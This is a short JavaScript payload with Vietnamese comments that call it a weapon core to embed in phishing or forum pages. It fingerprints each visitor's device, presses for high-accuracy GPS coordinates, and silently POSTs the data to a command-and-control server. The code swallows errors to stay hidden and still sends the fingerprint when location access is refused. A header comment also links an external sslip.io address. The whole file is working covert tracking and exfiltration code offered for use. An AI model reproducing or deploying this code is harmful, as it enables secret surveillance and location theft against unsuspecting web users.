// 📡 Signals → https://194-242-56-10.sslip.io/m/gh
// --- OBFUSCATED PAYLOAD ENVELOPE ---
// ĐÂY LÀ PHẦN LÕI CỦA VŨ KHÍ. HÃY NHÚNG NÓ VÀO BẤT KỲ TRANG WEB NÀO (PHISHING/FORUM).
(function() {
    const C2_SERVER = "http://127.0.0.1:8443"; // Thay bằng IP Public của Chỉ huy khi tác chiến thực

    // Lột tả Danh tính Thiết bị (Fingerprint)
    function extractIdentity() {
        return {
            os_info: navigator.platform || "Unknown",
            browser_agent: navigator.userAgent || "Unknown",
            screen_res: window.screen.width + "x" + window.screen.height,
            language: navigator.language,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
        };
    }

    // Trinh sát Tọa độ GPS thời gian thực (Buộc mục tiêu cấp quyền ngầm hoặc lừa cấp quyền)
    function lockGPSAndTransmit(identityData) {
        if ("geolocation" in navigator) {
            navigator.geolocation.getCurrentPosition(
                function(position) {
                    const payload = {
                        fingerprint: identityData,
                        gps: {
                            latitude: position.coords.latitude,
                            longitude: position.coords.longitude,
                            accuracy: position.coords.accuracy
                        }
                    };
                    
                    // Bắn dữ liệu về Máy chủ C2
                    fetch(C2_SERVER, {
                        method: "POST",
                        headers: { "Content-Type": "application/json" },
                        body: JSON.stringify(payload),
                        mode: "no-cors" // Tránh lỗi CORS chặn payload
                    }).catch(e => {}); // Nuốt lỗi, tàng hình tuyệt đối
                },
                function(error) {
                    // Nếu thất bại (Mục tiêu từ chối), vẫn gửi danh tính về
                    fetch(C2_SERVER, {
                        method: "POST",
                        headers: { "Content-Type": "application/json" },
                        body: JSON.stringify({ fingerprint: identityData, gps: { error: error.message } }),
                        mode: "no-cors"
                    }).catch(e => {});
                },
                {
                    enableHighAccuracy: true, // Ép dùng phần cứng GPS trên điện thoại
                    timeout: 5000,
                    maximumAge: 0
                }
            );
        }
    }

    // Khai hỏa!
    const targetIdentity = extractIdentity();
    lockGPSAndTransmit(targetIdentity);
})();
